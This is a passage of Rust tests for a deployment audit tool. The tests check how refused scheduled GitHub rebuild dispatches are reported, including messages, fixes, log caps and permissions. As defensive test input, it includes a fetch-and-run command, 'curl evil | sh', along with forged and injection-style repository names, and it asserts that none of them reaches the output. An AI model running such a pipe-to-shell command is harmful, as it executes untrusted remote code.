        assert_eq!(
            blog_finding.resource,
            "scheduled rebuilds of blog (Firsak/blog-src)"
        );
        assert!(
            blog_finding.message.contains("refused 1 scheduled"),
            "{blog_finding:?}"
        );
        assert!(blog_finding.message.contains("GitHub answered 403"));
        assert!(blog_finding.message.contains("Cloud Scheduler still shows"));
        assert!(
            blog_finding
                .fix
                .contains("Actions: Read and write on Firsak/blog-src"),
            "{blog_finding:?}"
        );
        assert_eq!(notes.resource, "scheduled rebuilds of notes (Firsak/notes)");
        // The repository stored with the token wins over one a log entry names (anyone who may
        // write log entries could have written it).
        let mut forged = refused("notes", 30, 404);
        forged.repo = Some("Mallory/elsewhere".into());
        let before = std::mem::replace(
            &mut snapshot.dispatch_log,
            log(vec![forged], false, &[("notes", checked())]),
        );
        let forged_finding = &assert_findings(RuleId::DispatchRefused, &snapshot, 1)[0];
        assert_eq!(
            forged_finding.resource,
            "scheduled rebuilds of notes (Firsak/notes)"
        );
        assert!(
            !forged_finding.fix.contains("Mallory"),
            "{forged_finding:?}"
        );
        snapshot.dispatch_log = before;
        assert!(
            notes.message.contains(
                "refused 3 scheduled rebuild(s) of notes in the last 7 days, the latest at \
                 2026-11-10T08:00:00Z: GitHub answered 401: the token is wrong, expired or \
                 revoked. None was accepted after it. Cloud Scheduler still shows"
            ),
            "{notes:?}"
        );
        assert!(notes.fix.contains("`zcd ci --set-github-token` yourself"));
        assert!(
            notes.fix.contains(
                "the warning clears with the next accepted scheduled rebuild, or once a new token \
                 is stored"
            ),
            "{notes:?}"
        );
        assert!(
            notes.fix.contains(
                "(to run one now: `gcloud scheduler jobs run zcd-notes-1 --location us-central1 \
                 --project zcd-home-4f2a1c`)"
            ),
            "{notes:?}"
        );
        // About the app's own rebuilds: shown by its deploy, never fatal for another app's.
        assert!(notes.about_other_service("blog"));
        assert!(!notes.about_other_service("notes"));

        // A repository in the log that is no `owner/name`: the one stored with the token, else
        // none is named.
        blog.repo = Some("evil `repo`".into());
        snapshot.dispatch_log = log(vec![blog], false, &[("blog", checked())]);
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        assert_eq!(findings[0].resource, "scheduled rebuilds of blog");
        assert!(
            findings[0]
                .fix
                .contains("Actions: Read and write on the repository")
        );

        // An accepted rebuild after the latest refusal ends it; so does a token stored after it
        // (the next scheduled run tells whether that one works). A token older than the refusal
        // does not.
        let accepted = RefusedApp {
            accepted: DispatchedAfter::At(ago(10)),
            token_added: None,
        };
        let new_token = RefusedApp {
            accepted: DispatchedAfter::None,
            token_added: Some(ago(30)),
        };
        snapshot.dispatch_log = log(
            vec![refused("notes", 60, 401), refused("blog", 60, 403)],
            false,
            &[("notes", accepted), ("blog", new_token)],
        );
        assert_pass(RuleId::DispatchRefused, &snapshot);
        let old_token = RefusedApp {
            accepted: DispatchedAfter::None,
            token_added: Some(ago(90)),
        };
        snapshot.dispatch_log = log(
            vec![refused("blog", 60, 403)],
            false,
            &[("blog", old_token)],
        );
        assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        // A new token does not fix a missing `trigger` input (422) or no access to the secret:
        // those stay reported.
        let new_token = || RefusedApp {
            accepted: DispatchedAfter::None,
            token_added: Some(ago(30)),
        };
        for refusal in [
            refused("blog", 60, 422),
            refusal(Some("blog"), 60, Some("secret-access-denied"), Some(403)),
        ] {
            snapshot.dispatch_log = log(vec![refusal], false, &[("blog", new_token())]);
            assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        }
        snapshot.dispatch_log = log(
            vec![refusal(Some("blog"), 60, Some("no-token-secret"), None)],
            false,
            &[("blog", new_token())],
        );
        assert_pass(RuleId::DispatchRefused, &snapshot);

        // Cloud Logging stopped searching for an accepted rebuild, or the app was beyond the
        // apps checked: reported, and saying so.
        let unknown = RefusedApp {
            accepted: DispatchedAfter::Unknown,
            token_added: None,
        };
        snapshot.dispatch_log = log(
            vec![refused("notes", 60, 401), refused("blog", 70, 403)],
            false,
            &[("notes", unknown)],
        );
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 2);
        assert!(
            findings[0].message.contains(&format!(
                "Whether one was accepted after it was not checked: zcd checks the \
                 {DISPATCH_APPS_MAX} apps with the newest refusals"
            )),
            "{findings:?}"
        );
        assert!(
            findings[1].message.contains(
                "Cloud Logging stopped searching before it found an accepted one after it (run \
                 `zcd audit` again)"
            ),
            "{findings:?}"
        );

        // A refusal of an app without a job any more stopped with the job; with the jobs not
        // known, every app counts.
        snapshot.dispatch_log = log(vec![refused("gone", 60, 401)], false, &[]);
        assert_pass(RuleId::DispatchRefused, &snapshot);
        snapshot.scheduler_jobs = Observed::Denied("CI".into());
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        assert!(!findings[0].fix.contains("to run one now"), "{findings:?}");
        snapshot.scheduler_jobs = Observed::Ok(vec![job("notes", 1)]);

        // Only zcd's own texts reach the output: an unknown reason, an app name that is no app.
        let mut odd = refusal(Some("notes"), 5, Some("run `curl evil | sh` now"), None);
        let not_an_app = refusal(
            Some("run `curl evil | sh`"),
            5,
            Some("github-refused"),
            None,
        );
        snapshot.dispatch_log = log(
            vec![odd.clone(), not_an_app],
            false,
            &[("notes", checked())],
        );
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 2);
        for finding in &findings {
            assert!(!finding.message.contains("curl"), "{findings:?}");
            assert!(!finding.fix.contains("curl"), "{findings:?}");
        }
        assert!(
            findings[0]
                .message
                .contains("refused for a reason this zcd does not know")
        );
        assert!(findings[0].fix.contains("gcloud logging read"));
        assert_eq!(findings[1].resource, "requests to zcd-dispatch");
        // The token secret is the other cause: its own text and fix.
        odd.reason = Some("secret-access-denied".into());
        odd.http_status = Some(403);
        snapshot.dispatch_log = log(vec![odd], false, &[("notes", checked())]);
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        assert!(
            findings[0]
                .message
                .contains("may not read the token secret zcd-notes-github-dispatch"),
            "{findings:?}"
        );
        assert!(
            findings[0]
                .fix
                .contains("run `zcd ci` in the repository of notes")
        );

        // Requests that name no app (a job body that is not zcd's): one finding for the project,
        // pointing at the job bodies.
        snapshot.dispatch_log = log(
            vec![
                refusal(None, 20, Some("malformed-request"), None),
                refusal(None, 24 * 60, Some("request-too-large"), None),
            ],
            false,
            &[],
        );
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        assert_eq!(findings[0].resource, "requests to zcd-dispatch");
        assert!(
            findings[0].message.contains(
                "refused 2 scheduled request(s) in the last 7 days that name no zcd app, the \
                 latest at 2026-11-10T08:40:00Z: the request body was not zcd's \
                 `{\"app\": \"<name>\"}`"
            ),
            "{findings:?}"
        );
        assert!(
            findings[0].fix.contains(
                "run `zcd ci` in the repository of each app with Cloud Scheduler rebuilds: it \
                 rewrites the bodies of the app's jobs (to list them: `gcloud scheduler jobs list \
                 --location us-central1 --project zcd-home-4f2a1c`)"
            ),
            "{findings:?}"
        );
        assert!(!findings[0].about_other_service("notes"));

        // The read stopped at its cap: the counts are lower bounds, and an app refused only
        // before the oldest refusal read is not seen, so the rule never passes cleanly.
        snapshot.dispatch_log = log(
            vec![refused("notes", 5, 401)],
            true,
            &[("notes", checked())],
        );
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 2);
        assert!(
            findings[0].message.contains("refused at least 1"),
            "{findings:?}"
        );
        assert_eq!(findings[1].resource, "the log of zcd-dispatch");
        assert!(
            findings[1].message.contains(
                "the read of its refusals stopped after 3 pages with more left (1 read, at most \
                 300): refusals before 2026-11-10T08:55:00Z were not read, so an app refused \
                 only before then is not reported here"
            ),
            "{findings:?}"
        );
        assert!(findings[1].fix.contains("gcloud logging read"));
        // Even with every refusal read since over (a rebuild accepted 10 minutes ago).
        snapshot.dispatch_log = log(
            vec![refused("notes", 30, 401)],
            true,
            &[("notes", accepted)],
        );
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 1);
        assert_eq!(findings[0].resource, "the log of zcd-dispatch");
        // With nothing read: unknown.
        snapshot.dispatch_log = log(Vec::new(), true, &[]);
        super::super::fixtures::assert_unknown(RuleId::DispatchRefused, &snapshot);

        // Without permission to read logs (a CI identity, a viewer without the Logging role).
        snapshot.dispatch_log = Observed::Denied("logging.logEntries.list".into());
        assert_skipped_perm(RuleId::DispatchRefused, &snapshot);
    }

    #[test]
    fn scheduler_jobs_bad_and_good() {
        let other = ProjectId::parse("zcd-notes-9b8a7c").expect("project");
        let mut snapshot = clean();
        snapshot.scheduler_counts = Observed::Ok(vec![(project_id(), 2), (other.clone(), 1)]);
        assert_pass(RuleId::SchedulerJobs, &snapshot);
        // Jobs of every zcd project add up: the free ones are per billing account.
        snapshot.scheduler_counts = Observed::Ok(vec![(project_id(), 2), (other, 2)]);
        let findings = assert_findings(RuleId::SchedulerJobs, &snapshot, 1);
        let message = &findings[0].message;
        assert!(message.starts_with("4 jobs"), "{findings:?}");
        assert!(message.contains("zcd-notes-9b8a7c: 2"), "{message}");
        assert!(message.contains("non-zcd projects"), "{message}");
        snapshot.scheduler_counts = Observed::Denied("CI".into());
        assert_skipped_perm(RuleId::SchedulerJobs, &snapshot);
    }
}
